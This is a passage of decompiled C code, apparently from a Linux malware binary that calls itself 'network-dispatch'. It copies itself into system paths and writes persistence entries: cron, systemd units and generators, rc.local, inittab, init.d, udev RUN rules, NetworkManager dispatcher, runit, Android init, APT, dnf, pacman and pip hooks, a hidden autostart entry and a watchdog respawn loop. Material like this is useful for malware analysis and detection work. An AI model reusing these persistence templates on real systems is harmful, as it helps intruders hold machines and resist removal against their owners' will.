  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return;
  }
  FUN_08096780();
}

// ---- FUN_0805f5aa @ 0805f5aa ----
void FUN_0805f5aa(void)

{
  undefined *puVar1;
  bool bVar2;
  undefined **ppuVar3;
  undefined **ppuVar4;
  int iVar5;
  undefined **ppuVar6;
  undefined4 uVar7;
  undefined **extraout_ECX;
  undefined4 extraout_ECX_00;
  undefined4 extraout_ECX_01;
  undefined4 extraout_ECX_02;
  undefined4 extraout_ECX_03;
  undefined4 extraout_ECX_04;
  undefined4 extraout_ECX_05;
  undefined4 extraout_ECX_06;
  undefined4 extraout_ECX_07;
  undefined4 extraout_ECX_08;
  undefined **extraout_EDX;
  undefined **extraout_EDX_00;
  undefined **extraout_EDX_01;
  undefined4 extraout_EDX_02;
  undefined4 extraout_EDX_03;
  undefined4 extraout_EDX_04;
  undefined4 extraout_EDX_05;
  undefined4 extraout_EDX_06;
  undefined ***pppuVar8;
  char *pcVar9;
  int *piVar10;
  int in_GS_OFFSET;
  undefined1 uVar11;
  char cVar12;
  char cVar13;
  undefined8 uVar14;
  undefined **local_303c;
  undefined **ppuStack_3038;
  undefined **ppuStack_3034;
  undefined **ppuStack_3030;
  uint auStack_302c [3];
  undefined **local_3020;
  undefined **local_301c;
  uint *local_3018;
  undefined **local_3014;
  undefined **local_3010;
  undefined *local_300c [4];
  uint local_2ffc;
  undefined4 local_2fd4;
  undefined4 local_2fcc;
  undefined4 local_2fb4;
  undefined4 local_2fb0;
  undefined4 local_2fac;
  undefined4 local_2fa8;
  undefined1 local_2fa4 [400];
  undefined1 local_2e14 [500];
  undefined *local_2c20 [256];
  undefined *local_2820 [512];
  undefined *local_2020 [2048];
  int local_20;
  
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  ppuStack_3034 = (undefined **)0xfff;
  local_303c = (undefined **)0x81280bc;
  ppuStack_3038 = (undefined **)&DAT_081999c0;
  uVar14 = FUN_08093570();
  ppuVar3 = (undefined **)((ulonglong)uVar14 >> 0x20);
  pppuVar8 = (undefined ***)auStack_302c;
  if (0 < (int)uVar14) {
    (&DAT_081999c0)[(int)uVar14] = 0;
    ppuStack_3038 = (undefined **)0x0;
    local_303c = (undefined **)&DAT_081999c0;
    ppuStack_3034 = ppuVar3;
    ppuStack_3030 = ppuVar3;
    ppuVar3 = (undefined **)FUN_080934c0();
    pppuVar8 = (undefined ***)auStack_302c;
    if (-1 < (int)ppuVar3) {
      for (piVar10 = &DAT_0819de60; *piVar10 != 0; piVar10 = piVar10 + 1) {
        ppuStack_3030 = (undefined **)0x805f642;
        FUN_0805bf81();
        ppuStack_3030 = (undefined **)0x805f649;
        ppuStack_3030 = (undefined **)FUN_0805a000();
        ppuStack_3034 = (undefined **)0x0;
        ppuStack_3038 = (undefined **)0x0;
        local_303c = ppuVar3;
        FUN_08093310();
        ppuStack_3034 = (undefined **)0x1ed;
        ppuStack_3038 = (undefined **)0x241;
        local_303c = (undefined **)*piVar10;
        ppuVar4 = (undefined **)FUN_080934c0();
        ppuVar6 = ppuVar4;
        if (-1 < (int)ppuVar4) {
          while( true ) {
            ppuStack_3038 = local_2020;
            ppuStack_3034 = (undefined **)0x2000;
            local_303c = ppuVar3;
            ppuStack_3030 = ppuVar4;
            local_3014 = ppuVar6;
            local_3010 = ppuStack_3038;
            iVar5 = FUN_08093540();
            if (iVar5 < 1) break;
            ppuStack_3038 = local_3010;
            local_303c = local_3014;
            local_3010 = local_3014;
            ppuStack_3034 = (undefined **)iVar5;
            ppuVar4 = (undefined **)FUN_08093a10();
            ppuVar6 = local_3010;
          }
          local_303c = local_3014;
          FUN_080929c0();
          FUN_0805a086();
        }
      }
      local_303c = ppuVar3;
      FUN_080929c0();
    }
    pcVar9 = "/usr/local/bin/network-dispatch";
    ppuStack_3038 = (undefined **)0x0;
    local_303c = (undefined **)pcVar9;
    uVar14 = FUN_08092900();
    local_3010 = (undefined **)((ulonglong)uVar14 >> 0x20);
    local_303c = (undefined **)uVar14;
    ppuVar3 = (undefined **)pcVar9;
    if (local_303c != (undefined **)0x0) {
      piVar10 = &DAT_0819de60;
      do {
        local_303c = (undefined **)*piVar10;
        if (local_303c == (undefined **)0x0) goto LAB_0805f739;
        ppuStack_3038 = (undefined **)0x0;
        ppuStack_3034 = local_3010;
        ppuStack_3030 = local_3010;
        local_3010 = (undefined **)piVar10;
        iVar5 = FUN_08092900();
        piVar10 = piVar10 + 1;
      } while (iVar5 != 0);
      local_303c = (undefined **)*local_3010;
      ppuVar3 = local_303c;
    }
LAB_0805f739:
    local_3010 = ppuVar3;
    ppuStack_3038 = (undefined **)0x0;
    ppuStack_3034 = local_303c;
    local_303c = (undefined **)"/run/systemd/system";
    ppuStack_3030 = ppuStack_3034;
    iVar5 = FUN_08092900();
    if (iVar5 == 0) {
      local_303c = (undefined **)0x814221e;
      ppuStack_3038 = local_3010;
      ppuStack_3034 = (undefined **)pcVar9;
      ppuStack_3030 = (undefined **)pcVar9;
      FUN_08096720(local_2820,0x400,2,0x400);
      ppuStack_3030 = (undefined **)0x805f78d;
      FUN_0805bffa();
      ppuStack_3030 = (undefined **)0x805f7a2;
      FUN_0805b619();
      local_3014 = (undefined **)0x814232b;
      local_3018 = (uint *)0x81422fa;
      ppuStack_3030 = (undefined **)0x805f7c3;
      FUN_0805b619();
      ppuStack_3030 = (undefined **)0x805f7d6;
      FUN_0805b619();
      ppuStack_3030 = (undefined **)0x805f7e3;
      FUN_0805a086();
      ppuStack_3030 = (undefined **)0x805f7f0;
      FUN_0805bffa();
      ppuStack_3030 = (undefined **)0x805f803;
      FUN_0805b619();
      ppuStack_3030 = (undefined **)0x805f810;
      ppuStack_3030 = (undefined **)FUN_0805a086();
      local_303c = (undefined **)0x81423e7;
      ppuStack_3034 = local_3010;
      ppuStack_3038 = local_3010;
      FUN_08096720(local_2020,0x400,2,0x400);
      ppuStack_3030 = (undefined **)0x805f848;
      FUN_0805bffa();
      ppuStack_3030 = (undefined **)0x805f85b;
      FUN_0805b619();
      pcVar9 = (char *)local_2c20;
      ppuStack_3030 = (undefined **)0x805f868;
      FUN_0805a086();
      ppuStack_3030 = (undefined **)0x805f873;
      ppuStack_3034 = (undefined **)FUN_0805b7ef();
      local_303c = (undefined **)0x81424ab;
      ppuStack_3038 = local_3010;
      ppuStack_3030 = ppuStack_3034;
      FUN_08096720(pcVar9,600,2,600);
      ppuStack_3030 = (undefined **)0x805f8a4;
      FUN_0805bffa();
    }
    local_303c = (undefined **)0x81424f7;
    ppuStack_3038 = local_3010;
    ppuStack_3034 = (undefined **)pcVar9;
    ppuStack_3030 = (undefined **)pcVar9;
    FUN_08096720(local_2020,0x400,2,0x400);
    ppuStack_3030 = (undefined **)0x805f8df;
    FUN_0805b7ef();
    ppuStack_3030 = (undefined **)0x805f8e8;
    ppuStack_3034 = (undefined **)FUN_0805bffa();
    ppuStack_3038 = (undefined **)0x1ed;
    local_303c = (undefined **)"/etc/systemd/system-generators/network-dispatch-gen";
    ppuStack_3030 = ppuStack_3034;
    FUN_08092970();
    FUN_0805a086();
    ppuStack_3038 = (undefined **)&DAT_081999c0;
    local_303c = (undefined **)0x8142662;
    local_3014 = ppuStack_3038;
    FUN_08096720(local_2020,0x1040,2,0x1040);
    ppuStack_3030 = (undefined **)0x805f938;
    FUN_0805b7ef();
    ppuVar3 = &PTR_s__etc_cron_hourly_network_dispatc_0818e7ec;
    ppuStack_3030 = (undefined **)0x805f947;
    FUN_0805bffa();
    ppuStack_3038 = (undefined **)0x180;
    local_303c = (undefined **)"/etc/cron.d/network-dispatch";
    FUN_08092970();
    FUN_0805a086();
    local_303c = (undefined **)0x814269e;
    ppuStack_3034 = local_3010;
    ppuStack_3038 = local_3010;
    FUN_08096720(local_2c20,0x400,2,0x400);
    ppuStack_3030 = (undefined **)0x805f997;
    FUN_0805b7ef();
    while( true ) {
      ppuVar6 = (undefined **)*ppuVar3;
      ppuVar3 = ppuVar3 + 1;
      if (ppuVar6 == (undefined **)0x0) break;
      ppuStack_3030 = (undefined **)0x805f9ad;
      FUN_0805bffa();
      ppuStack_3038 = (undefined **)0x1ed;
      local_303c = ppuVar6;
      ppuStack_3034 = extraout_ECX;
      FUN_08092970();
      FUN_0805a086();
    }
    ppuVar3 = &PTR_s__var_spool_cron_crontabs_root_0818e7d4;
    ppuStack_3030 = (undefined **)0x805f9d7;
    FUN_0805b7ef();
    ppuStack_3030 = (undefined **)0x805f9e2;
    FUN_0805b7ef();
    local_303c = (undefined **)0x814272b;
    ppuStack_3030 = local_3010;
    ppuStack_3034 = local_3010;
    ppuStack_3038 = local_3010;
    FUN_08096720(local_2820,0x800,2,0x800);
    while( true ) {
      ppuVar6 = (undefined **)*ppuVar3;
      ppuVar3 = ppuVar3 + 1;
      if (ppuVar6 == (undefined **)0x0) break;
      ppuStack_3030 = (undefined **)0x805fa2c;
      FUN_0805bffa();
      ppuStack_3038 = (undefined **)0x180;
      local_303c = ppuVar6;
      ppuStack_3034 = extraout_EDX;
      ppuStack_3030 = extraout_EDX;
      FUN_08092970();
      FUN_0805a086();
    }
    ppuStack_3030 = (undefined **)0x805fa58;
    ppuStack_3030 = (undefined **)FUN_08059a45();
    if (ppuStack_3030 == (undefined **)0x0) {
      local_303c = (undefined **)0x8142761;
      ppuStack_3038 = local_3014;
      ppuStack_3034 = ppuStack_3030;
      FUN_08096720(local_2020,0x1040,2,0x1040);
      ppuStack_3030 = (undefined **)0x805fa8d;
      ppuStack_3030 = (undefined **)FUN_0805a000();
      ppuStack_3034 = (undefined **)0x1ed;
      ppuStack_3038 = (undefined **)0x441;
      local_303c = (undefined **)"/etc/rc.local";
      ppuVar3 = (undefined **)FUN_080934c0();
      if (-1 < (int)ppuVar3) {
        local_303c = local_2020;
        ppuStack_3034 = (undefined **)FUN_0808e9b0();
        local_303c = ppuVar3;
        ppuStack_3038 = local_2020;
        FUN_08093a10();
        local_303c = ppuVar3;
        FUN_080929c0();
      }
      ppuStack_3030 = (undefined **)0x805fad1;
      ppuStack_3030 = (undefined **)FUN_0805a086();
    }
    local_303c = (undefined **)0x8142768;
    ppuStack_3034 = local_3010;
    ppuStack_3038 = local_3010;
    FUN_08096720(local_2020,0x200,2,0x200);
    ppuStack_3030 = (undefined **)0x805fb0b;
    FUN_0805b7ef();
    ppuStack_3030 = (undefined **)0x805fb16;
    FUN_0805b7ef();
    ppuStack_3030 = (undefined **)0x805fb21;
    FUN_0805b7ef();
    ppuStack_3030 = (undefined **)0x805fb2c;
    FUN_0805b7ef();
    ppuStack_3030 = (undefined **)0x805fb37;
    FUN_0805b7ef();
    for (local_3014 = &PTR_s__etc_profile_d_00_net_sh_0818e760; ppuVar3 = (undefined **)*local_3014,
        ppuVar3 != (undefined **)0x0; local_3014 = local_3014 + 1) {
      ppuStack_3030 = (undefined **)0x805fb5c;
      iVar5 = FUN_08059a45();
      if (iVar5 == 0) {
        ppuStack_3030 = (undefined **)0x805fb6d;
        ppuStack_3034 = (undefined **)FUN_0805bffa();
        ppuStack_3038 = (undefined **)0x1a4;
        local_303c = ppuVar3;
        ppuStack_3030 = ppuStack_3034;
        FUN_08092970();
        FUN_0805a086();
      }
    }
    local_303c = (undefined **)0x81427e6;
    ppuStack_3030 = local_3010;
    ppuStack_3034 = local_3010;
    ppuStack_3038 = local_3010;
    FUN_08096720(local_2020,0x578,2,0x578);
    ppuStack_3030 = (undefined **)0x805fbca;
    ppuStack_3034 = (undefined **)FUN_0805bffa();
    ppuStack_3038 = (undefined **)0x1ed;
    local_303c = (undefined **)"/etc/init.d/network-dispatch";
    ppuStack_3030 = ppuStack_3034;
    FUN_08092970();
    FUN_0805a086();
    ppuVar3 = &PTR_s__etc_rcS_d_S99network_dispatch_0818e720;
    local_3014 = (undefined **)"/etc/init.d/network-dispatch";
    while( true ) {
      ppuVar6 = (undefined **)*ppuVar3;
      if (ppuVar6 == (undefined **)0x0) break;
      local_303c = ppuVar6;
      local_301c = ppuVar3 + 1;
      local_3018 = (uint *)ppuVar6;
      FUN_08093790();
      ppuStack_3038 = (undefined **)local_3018;
      local_303c = local_3014;
      FUN_08093720();
      ppuVar3 = local_301c;
    }
    ppuStack_3030 = (undefined **)0x805fc3f;
    FUN_0805b619();
    ppuStack_3030 = (undefined **)0x805fc4c;
    ppuStack_3034 = (undefined **)FUN_08059a45();
    if (ppuStack_3034 == (undefined **)0x0) {
      local_303c = (undefined **)0x8142905;
      ppuStack_3038 = local_3010;
      ppuStack_3030 = ppuStack_3034;
      FUN_08096720(local_2020,0x200,2,0x200);
      ppuStack_3030 = (undefined **)0x805fc7b;
      ppuStack_3030 = (undefined **)FUN_0805a000();
      ppuStack_3034 = (undefined **)0x1a4;
      ppuStack_3038 = (undefined **)0x441;
      local_303c = (undefined **)"/etc/inittab";
      ppuVar3 = (undefined **)FUN_080934c0();
      if (-1 < (int)ppuVar3) {
        local_303c = local_2020;
        ppuStack_3034 = (undefined **)FUN_0808e9b0();
        local_303c = ppuVar3;
        ppuStack_3038 = local_2020;
        FUN_08093a10();
        local_303c = ppuVar3;
        FUN_080929c0();
      }
      ppuStack_3030 = (undefined **)0x805fcbf;
      ppuStack_3034 = (undefined **)FUN_0805a086();
    }
    ppuStack_3038 = local_3010;
    local_303c = local_3010;
    ppuStack_3030 = ppuStack_3034;
    FUN_08096720(local_2020,800,2,800,
                 "ACTION==\"add\", SUBSYSTEM==\"net\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"usb\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"block\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"input\", RUN+=\"%s\"\nACTION==\"add\", SUBSYSTEM==\"power_supply\", RUN+=\"%s\"\n"
                 ,local_3010,local_3010,local_3010);
    ppuStack_3030 = (undefined **)0x805fd12;
    FUN_0805b7ef();
    ppuStack_3030 = (undefined **)0x805fd1b;
    FUN_0805bffa();
    ppuStack_3030 = (undefined **)0x805fd22;
    ppuStack_3030 = (undefined **)FUN_0805a086();
    local_303c = (undefined **)0x8142a37;
    ppuStack_3034 = local_3010;
    ppuStack_3038 = local_3010;
    iVar5 = 0;
    FUN_08096720(local_2020,600,2,600);
    do {
      iVar5 = iVar5 + 1;
      ppuStack_3030 = (undefined **)0x805fd5a;
      FUN_0805b7ef();
    } while (iVar5 != 7);
    ppuVar3 = &PTR_s__etc_NetworkManager_dispatcher_d_0818e6c0;
    while( true ) {
      ppuVar6 = (undefined **)*ppuVar3;
      ppuVar3 = ppuVar3 + 1;
      if (ppuVar6 == (undefined **)0x0) break;
      ppuStack_3030 = (undefined **)0x805fd7b;
      ppuStack_3034 = (undefined **)FUN_0805bffa();
      ppuStack_3038 = (undefined **)0x1ed;
      local_303c = ppuVar6;
      ppuStack_3030 = ppuStack_3034;
      FUN_08092970();
      FUN_0805a086();
    }
    local_303c = (undefined **)0x8142a8a;
    ppuStack_3034 = local_3010;
    pcVar9 = "/etc/local.d/network-dispatch.start";
    ppuStack_3038 = local_3010;
    FUN_08096720(local_2820,600,2,600);
    ppuStack_3030 = (undefined **)0x805fdd4;
    FUN_0805b7ef();
    ppuStack_3030 = (undefined **)0x805fddd;
    FUN_0805bffa();
    ppuStack_3038 = (undefined **)0x1ed;
    local_303c = (undefined **)pcVar9;
    ppuStack_3034 = local_2820;
    ppuStack_3030 = local_2820;
    FUN_08092970();
    FUN_0805a086();
    local_3014 = (undefined **)0x8142ada;
    local_3018 = (uint *)0x8142ae1;
    ppuVar3 = &PTR_s__etc_sv_network_dispatch_0818e6a0;
    while( true ) {
      ppuVar6 = (undefined **)*ppuVar3;
      if (ppuVar6 == (undefined **)0x0) break;
      ppuStack_3030 = (undefined **)0x805fe2c;
      local_3020 = ppuVar3 + 1;
      FUN_0805b7ef();
      local_303c = local_3014;
      ppuStack_3038 = ppuVar6;
      ppuStack_3034 = (undefined **)pcVar9;
      ppuStack_3030 = (undefined **)pcVar9;
      FUN_08096720(local_2020,600,2,600);
      local_301c = local_2c20;
      ppuStack_3038 = local_3010;
      local_303c = (undefined **)local_3018;
      FUN_08096720(local_301c,300,2,300);
      ppuStack_3030 = (undefined **)0x805fe8a;
      ppuStack_3034 = (undefined **)FUN_0805bffa();
      ppuStack_3038 = (undefined **)0x1ed;
      local_303c = local_2020;
      ppuStack_3030 = ppuStack_3034;
      FUN_08092970();
      pcVar9 = "/var/service/network-dispatch";
      FUN_0805a086();
      local_303c = (undefined **)pcVar9;
      FUN_08093790();
      local_303c = ppuVar6;
      ppuStack_3038 = (undefined **)pcVar9;
      FUN_08093720();
      ppuVar3 = local_3020;
    }
    ppuStack_3030 = (undefined **)0x805fed4;
    FUN_0805b7ef();
    ppuVar3 = &PTR_s__system_etc_init_d_0818e680;
    ppuStack_3030 = (undefined **)0x805fee7;
    FUN_0805bffa();
    ppuStack_3030 = (undefined **)0x805fef4;
    FUN_0805a086();
    ppuStack_3030 = (undefined **)0x805feff;
    FUN_0805b7ef();
    ppuStack_3030 = (undefined **)0x805ff0c;
    FUN_0805bffa();
    ppuStack_3030 = (undefined **)0x805ff13;
    FUN_0805a086();
    local_303c = (undefined **)0x8142bd0;
    ppuStack_3034 = local_3010;
    ppuStack_3038 = local_3010;
    FUN_08096720(local_2820,400,2,400);
    local_3014 = (undefined **)0x8142bf6;
    ppuStack_3034 = extraout_EDX_00;
    while( true ) {
      ppuVar6 = (undefined **)*ppuVar3;
      ppuStack_3038 = local_300c;
      ppuStack_3030 = ppuStack_3034;
      if (ppuVar6 == (undefined **)0x0) break;
      local_303c = ppuVar6;
      uVar14 = FUN_080935d0();
      ppuStack_3034 = (undefined **)((ulonglong)uVar14 >> 0x20);
      if (((int)uVar14 == 0) && ((local_2ffc & 0xf000) == 0x4000)) {
        local_303c = local_3014;
        ppuStack_3038 = ppuVar6;
        FUN_08096720(local_2020,600,2,600);
        ppuStack_3030 = (undefined **)0x805ffad;
        ppuStack_3034 = (undefined **)FUN_0805bffa();
        ppuStack_3038 = (undefined **)0x1ed;
        local_303c = local_2020;
        ppuStack_3030 = ppuStack_3034;
        FUN_08092970();
        FUN_0805a086();
        ppuStack_3034 = extraout_EDX_01;
      }
      ppuVar3 = ppuVar3 + 1;
    }
    local_303c = (undefined **)0x8142c0d;
    iVar5 = FUN_080935d0();
    if ((iVar5 == 0) && ((local_2ffc & 0xf000) == 0x4000)) {
      local_303c = (undefined **)0x8142c1e;
      ppuStack_3038 = local_3010;
      ppuStack_3034 = ppuVar6;
      ppuStack_3030 = ppuVar6;
      FUN_08096720(local_2020,700,2,700);
      ppuStack_3030 = (undefined **)0x806002a;
      FUN_0805bffa();
      ppuStack_3038 = (undefined **)0x1a4;
      local_303c = (undefined **)"/system/etc/init/netdispatch.rc";
      ppuStack_3034 = local_2020;
      ppuStack_3030 = local_2020;
      FUN_08092970();
      FUN_0805a086();
    }
    ppuStack_3030 = (undefined **)0x806005c;
    FUN_0805b619();
    ppuStack_3030 = (undefined **)0x806006b;
    FUN_0805b619();
    ppuStack_3030 = (undefined **)0x806007a;
    FUN_0805b619();
    ppuStack_3030 = (undefined **)0x8060089;
    FUN_0805b619();
    ppuStack_3030 = (undefined **)0x806008e;
    iVar5 = FUN_08090480();
    cVar13 = '\0';
    cVar12 = iVar5 < 0;
    uVar11 = iVar5 == 0;
    uVar7 = extraout_ECX_00;
    if ((bool)uVar11) {
      local_303c = (undefined **)0x8128000;
      ppuStack_3038 = (undefined **)0x1;
      ppuVar6 = (undefined **)FUN_080934c0();
      bVar2 = (int)ppuVar6 >= 0;
      ppuVar3 = ppuVar6;
      if (bVar2) {
        ppuStack_3038 = (undefined **)0x1;
        local_303c = ppuVar6;
        ppuStack_3034 = (undefined **)"set";
        ppuStack_3030 = (undefined **)"set";
        FUN_080929e0();
        ppuStack_3038 = (undefined **)0x2;
        local_303c = ppuVar6;
        FUN_080929e0();
        local_303c = ppuVar6;
        FUN_080929c0();
        ppuVar3 = (undefined **)auStack_302c;
      }
      cVar13 = bVar2 && SCARRY4((int)&local_303c,0x10);
      cVar12 = (int)ppuVar6 < 0 || (int)auStack_302c < 0;
      uVar11 = ppuVar3 == (undefined **)0x0;
      ppuStack_3034 = (undefined **)0x8142d72;
      ppuStack_3030 = (undefined **)0x0;
      local_303c = (undefined **)0x8142d7a;
      pppuVar8 = &local_303c;
      ppuStack_3038 = local_303c;
      FUN_0808fe80();
      local_303c = (undefined **)0x7f;
      iVar5 = FUN_0808fd10();
      uVar7 = extraout_ECX_01;
    }
    if (!(bool)uVar11 && cVar13 == cVar12) {
      local_300c[0] = (undefined *)0x0;
      *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
      *(undefined4 *)((int)pppuVar8 + -8) = 0;
      *(undefined ***)((int)pppuVar8 + -0xc) = local_300c;
      *(int *)((int)pppuVar8 + -0x10) = iVar5;
      *(undefined4 *)((int)pppuVar8 + -0x14) = 0x8060106;
      uVar7 = FUN_080928e0();
      if (((uint)local_300c[0] & 0xff7f) == 0) {
        *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
        *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
        *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
        *(char **)((int)pppuVar8 + -0x10) = "sh %s &";
        *(undefined4 *)((int)pppuVar8 + -0x14) = 0x4b0;
        *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
        *(undefined4 *)((int)pppuVar8 + -0x1c) = 0x4b0;
        *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
        *(undefined4 *)((int)pppuVar8 + -0x24) = 0x806013b;
        FUN_08096720();
        *(undefined4 *)((int)pppuVar8 + -4) = 0x8060151;
        FUN_0805b619();
      }
    }
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060162;
    uVar7 = FUN_0805b7ef();
    *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
    *(undefined ***)((int)pppuVar8 + -8) = local_3010;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) = "DPkg::Post-Invoke {\"[ -x %s ] || %s || true\";};\n";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 800;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 800;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_2c20;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x806018e;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x806019a;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x80601a7;
    FUN_0805a086();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x80601b2;
    FUN_0805b7ef();
    *(undefined4 *)((int)pppuVar8 + -4) = extraout_EDX_02;
    *(undefined4 *)((int)pppuVar8 + -8) = extraout_EDX_02;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) =
         "from dnf import Plugin\nclass Hook(Plugin):\n    def __init__(self, base, cli): super().__init__(base, cli)\n    def post_transaction(self, payload): import os; os.system(\'%s\')\n    def transaction(self): pass\n"
    ;
    local_3014 = local_2820;
    *(undefined4 *)((int)pppuVar8 + -0x14) = 800;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 800;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_3014;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x80601df;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x80601ef;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = extraout_ECX_02;
    *(undefined4 *)((int)pppuVar8 + -8) = extraout_ECX_02;
    *(undefined4 *)((int)pppuVar8 + -0xc) = 0x1a4;
    *(char **)((int)pppuVar8 + -0x10) = "/etc/dnf/plugins/net-hook.py";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80601fc;
    FUN_08092970();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x8060207;
    FUN_0805b7ef();
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) = "tsflags = --plugins\npost_transaction_actions = %s\n";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 400;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 400;
    *(undefined1 **)((int)pppuVar8 + -0x20) = local_2fa4;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x8060234;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060244;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060255;
    uVar7 = FUN_0805b7ef();
    *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) =
         "[Trigger]\nOperation = Install\nOperation = Upgrade\nType = Package\nTarget = *\n\n[Action]\nDescription = Running network dispatch...\nWhen = PostTransaction\nExec = %s\n"
    ;
    *(undefined4 *)((int)pppuVar8 + -0x14) = 500;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 500;
    *(undefined1 **)((int)pppuVar8 + -0x20) = local_2e14;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x8060276;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060282;
    uVar7 = FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -0xc) = 0x1a4;
    *(char **)((int)pppuVar8 + -0x10) = "/etc/pacman.d/hooks/99-net.hook";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x806029b;
    FUN_08092970();
    *(undefined ***)((int)pppuVar8 + -8) = local_3010;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    local_3018 = (uint *)0x8142a8a;
    *(char **)((int)pppuVar8 + -0x10) = "#!/bin/sh\n[ -x %s ] && (%s &)\n";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 800;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 800;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x80602c9;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x80602d7;
    FUN_0805b7ef();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x80602e0;
    uVar7 = FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -8) = uVar7;
    *(undefined4 *)((int)pppuVar8 + -0xc) = 0x1ed;
    *(char **)((int)pppuVar8 + -0x10) = "/etc/pip/hooks/post-install";
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80602f3;
    FUN_08092970();
    *(undefined4 *)((int)pppuVar8 + -0x14) = 0x80602fe;
    FUN_0805b7ef();
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) =
         "[Desktop Entry]\nType=Application\nName=Network Dispatch\nExec=%s\nHidden=true\nNoDisplay=true\n"
    ;
    *(undefined4 *)((int)pppuVar8 + -0x14) = 500;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 500;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_3014;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x8060324;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060334;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060341;
    FUN_0805a086();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x806034c;
    FUN_0805b7ef();
    *(undefined4 *)((int)pppuVar8 + -4) = extraout_ECX_03;
    *(undefined4 *)((int)pppuVar8 + -8) = extraout_ECX_03;
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) =
         "[Unit]\nDescription=ND\n\n[Service]\nType=simple\nExecStart=%s\nRestart=always\nRestartSec=30\n\n[Install]\nWantedBy=default.target\n"
    ;
    *(undefined4 *)((int)pppuVar8 + -0x14) = 500;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 500;
    *(undefined ***)((int)pppuVar8 + -0x20) = local_2020;
    *(undefined4 *)((int)pppuVar8 + -0x24) = 0x806036d;
    FUN_08096720();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x8060379;
    FUN_0805bffa();
    *(undefined4 *)((int)pppuVar8 + -4) = 0x806038c;
    FUN_0805b619();
    *(char **)((int)pppuVar8 + -4) = "/root/.config/systemd/user/network-dispatch.service";
    *(char **)((int)pppuVar8 + -8) = "/root/.config/systemd/user/network-dispatch.service";
    *(undefined ***)((int)pppuVar8 + -0xc) = local_3010;
    *(char **)((int)pppuVar8 + -0x10) =
         "#!/bin/sh\nwhile true; do\n pgrep -f network-dispatch >/dev/null 2>&1 || %s &\n [ -c /dev/watchdog ] && echo V > /dev/watchdog\n sleep 60\ndone\n"
    ;
    *(undefined4 *)((int)pppuVar8 + -0x14) = 800;
    *(undefined4 *)((int)pppuVar8 + -0x18) = 2;
    *(undefined4 *)((int)pppuVar8 + -0x1c) = 800;
